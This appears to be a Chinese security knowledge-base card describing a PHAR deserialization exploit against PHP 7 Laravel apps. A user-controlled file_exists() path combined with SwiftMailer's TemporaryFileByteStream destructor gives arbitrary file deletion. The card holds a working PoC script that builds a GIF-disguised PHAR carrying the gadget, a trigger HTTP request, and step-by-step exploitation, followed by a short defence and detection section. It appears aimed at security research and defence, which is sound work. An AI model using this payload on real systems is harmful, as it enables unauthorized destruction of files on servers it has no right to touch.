---
id: web-php-deserialization-swiftmailer-temporaryfilebytestream-phar-file-delete
title: PHAR 反序列化任意文件删除：file_exists 用户可控路径触发 phar://，SwiftMailer TemporaryFileByteStream::__destruct 执行 unlink
type: scenario
domain: web
path: web/php/deserialization
technique: swiftmailer-temporaryfilebytestream-phar-file-delete
tags:
- php
- phar
- deserialization
- swiftmailer
- file-delete
- gadget
- laravel
- pop-chain
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1419
  verified_at: '2026-12-20T10:35:17+08:00'
  notes: 已对照原文核对：UploadController@check 的 file_exists($path.$filename) 可控触发 phar://、Swift_ByteStream_TemporaryFileByteStream::__destruct unlink、serialize 长度前缀修正等与原文一致；未实际复现。
url: /docs/web/php/deserialization/web-php-deserialization-swiftmailer-temporaryfilebytestream-phar-file-delete/
draft: false
kb_aliases:
- Swift_ByteStream_TemporaryFileByteStream 反序列化
- swiftmailer phar 任意文件删除
- file_exists 触发 phar 反序列化
- Laravel 默认组件 phar 删文件
- TemporaryFileByteStream __destruct unlink
---

## 一句话结论

当 PHP 应用把用户可控字符串传进 `file_exists()` 等文件函数时，传入 `phar://<上传的伪造图片>.gif` 即可触发 PHAR metadata 自动反序列化（PHP < 8.0）；配合 Laravel 默认依赖 SwiftMailer 的 `Swift_ByteStream_TemporaryFileByteStream::__destruct()`——直接对对象内部 `path` 执行 `@unlink()`——就构成一条任意文件删除利用链。

## 原理

- **PHAR 触发**：PHP 7.x 及更早版本在通过 `phar://` stream wrapper 打开归档时会对 metadata 做 `unserialize()`；`file_exists("phar://...")`、`is_file`、`is_dir`、`stat`、`file_get_contents`、`md5_file` 等都会触发。PHP 8.0 起不再自动反序列化 metadata（仅显式访问 `getMetadata()` 等时才反序列化），故本链主要影响 PHP 7.x。
- **触发点**（原文 `UploadController::check`）：
  ```php
  $path = $request->input('path', $this->path);
  $filename = $request->input('filename', null);
  if ($filename) {
      if (!file_exists($path . $filename)) {
          Flash::error('磁盘文件已删除，刷新文件列表');
      } else {
          Flash::success('文件有效');
      }
  }
  ```
  `path`、`filename` 两个参数完全可控并直接拼接：`path=phar://<上传目录>&filename=/1.gif` 就拼成完整 `phar://` 路径进入 `file_exists()`。
- **上传落地**：上传接口只按 `getClientOriginalExtension()` 白名单（bmp/jpg/jpeg/png/gif），声明的 `UploadRequest` image 校验只是摆设；PHAR stub 写成 `GIF89a<?php __HALT_COMPILER(); ?>`，文件头是合法 GIF 魔数、扩展名 `.gif`，落在 `storage/app/public`。该目录不能直接 web 访问，但不影响 `phar://` 读取。
- **Gadget**：`Swift_ByteStream_TemporaryFileByteStream extends Swift_ByteStream_FileByteStream`：
  ```php
  public function __construct()
  {
      $filePath = tempnam(sys_get_temp_dir(), 'FileByteStream');
      if ($filePath === false) {
          throw new Swift_IoException('Failed to retrieve temporary file name.');
      }
      parent::__construct($filePath, true);
  }

  public function __destruct()
  {
      if (file_exists($this->getPath())) {
          @unlink($this->getPath());
      }
  }
  ```
  父类持有的 `path` 属性随序列化串可控；反序列化对象在请求结束销毁时进入 `__destruct` 删除 `path` 指向的任意文件。
- **payload 构造关键点**：`new Swift_ByteStream_TemporaryFileByteStream()` 生成的路径是 `tempnam` 的 `/tmp/FileByteStreamXXXXXX`（25 字符）。`serialize()` 后把该路径替换为目标绝对路径，**必须同步修改序列化字符串长度前缀** `s:25:"..."`（原文目标路径恰为 90 字符，作者用 `str_replace('25', '90', $a)` 把 `s:25:` 改成 `s:90:`）；不等长时须按 `strlen($target)` 修正，否则 `unserialize()` 返回 false。本地生成 PHAR 还需要 `phar.readonly=0`。
- **原文用途**：删除 Laravel 编译视图缓存 `storage/framework/views/<sha1>.php`，使 Blade 重新编译（见关联卡）。

## 触发条件

- PHP < 8.0（PHAR metadata 自动反序列化；更高版本除非应用显式访问 metadata）。
- 用户可控字符串进入 `file_exists`/`is_file`/`stat` 等文件函数，且能拼出 `phar://` 前缀（参数可控或可截断拼接）。
- 应用可加载 `Swift_ByteStream_TemporaryFileByteStream`（Laravel 5.x 默认依赖 swiftmailer/swiftmailer）。
- 存在文件上传或其他文件写入点可以落 PHAR 文件，且落盘路径已知/可预测。
- 本地能生成 PHAR 文件（`phar.readonly=0` 或用工具构造 PHAR 格式）。

## 利用步骤

1. 在本地装目标同版本依赖，实例化 gadget、序列化并 patch 路径与长度，再用 `Phar` 写入 metadata 与 `GIF89a` stub，输出 `.gif`。
2. 通过上传接口上传该 `.gif`，记录/推算其绝对路径（固定上传目录 + 原始文件名）。
3. 请求存在可控 `file_exists` 的接口，传 `path=phar://<上传目录>&filename=/<文件名>.gif`。
4. `file_exists` 打开 phar 触发 metadata 反序列化；请求结束对象销毁触发 `__destruct` → `unlink(目标路径)`。
5. 验证目标文件被删（如再访问依赖该文件的页面，或通过应用状态变化确认）。

## PoC

```php
<?php
// 本地生成 phar 图片马：php -d phar.readonly=0 payload.php
require __DIR__ . '/vendor/autoload.php';

$target = '/var/www/html/storage/framework/views/34e41df0934a75437873264cd28e2d835bc38772.php'; // 任意目标绝对路径

$obj = new Swift_ByteStream_TemporaryFileByteStream();
$s = serialize($obj);
// 把 tempnam 生成的 /tmp/FileByteStreamXXXXXX 换成目标路径，并同步修正字符串长度前缀（如 s:25 -> s:90）
$s = preg_replace('/\/tmp\/FileByteStream[A-Za-z0-9]{6}/', $target, $s);
$s = str_replace('s:25:"', 's:' . strlen($target) . ':"', $s);
$gadget = unserialize($s); // 长度不对会返回 false，必须校验

$p = new Phar(__DIR__ . '/1.phar');
$p->startBuffering();
$p->setStub('GIF89a<?php __HALT_COMPILER(); ?>');
$p->setMetadata($gadget);
$p->addFromString('1.txt', 'text');
$p->stopBuffering();
rename(__DIR__ . '/1.phar', __DIR__ . '/1.gif');
```

```http
POST /check HTTP/1.1
Content-Type: application/x-www-form-urlencoded

path=phar:///var/www/html/storage/app/public&filename=/1.gif&_token=<csrf>
```

（原文实测通过 `path=phar:///usr/share/nginx/html/storage/app/public` 与 `filename=/exp.gif` 拼接触发。）

## 变体与关联

- 变体：文件函数换成 `is_file()` / `is_dir()` / `file_get_contents()` / `md5_file()` / `stat()` 等，凡能接受 `phar://` 的都可触发。
- 变体：图片校验可换其它魔数（JPEG `\xff\xd8\xff` 等），或在 stub 中保留 `__HALT_COMPILER();` 前提下伪造成图片结构。
- 关联：`[[web-php-framework-laravel-compiled-view-sha1-expired-recompile]]`（原文删除的目标：Laravel 编译视图缓存，删后强制重编译）。
- 关联：`[[web-php-deserialization-phpoffice-xmlwriter-phar-file-delete]]`、`[[web-php-deserialization-tcpdf-destruct-destroy-imagekeys-unlink-file-delete]]`、`[[web-php-deserialization-thinkphp51-windows-removefiles-arbitrary-file-delete]]`（其它 PHAR/反序列化任意文件删除 gadget）。
- 边界：PHP 8.0+ 不再自动反序列化 PHAR metadata，`file_exists` 触发失效，需另找显式 metadata 访问点或其他原语；该 gadget 依赖 swiftmailer 存在。

## 检测与防御

- 不接受带 scheme 的路径：对 `path`/`filename` 做 basename 与白名单校验，拒绝 `phar://` 等 wrapper；或在入口注册 `stream_wrapper_unregister('phar')`（按需）。
- 升级 PHP 8.0+（metadata 延迟反序列化）并移除 swiftmailer 依赖（新版 Laravel 默认改用 symfony/mailer）。
- 上传侧：随机重命名、内容检测拦截含 PHAR 结构（`__HALT_COMPILER`）的文件，上传目录与 web 访问隔离。
- 监控：请求参数含 `phar://`、上传目录出现 `GIF89a` 头且含 `__HALT_COMPILER` 的文件、web 进程对非上传目录执行 unlink（审计日志/EDR）。
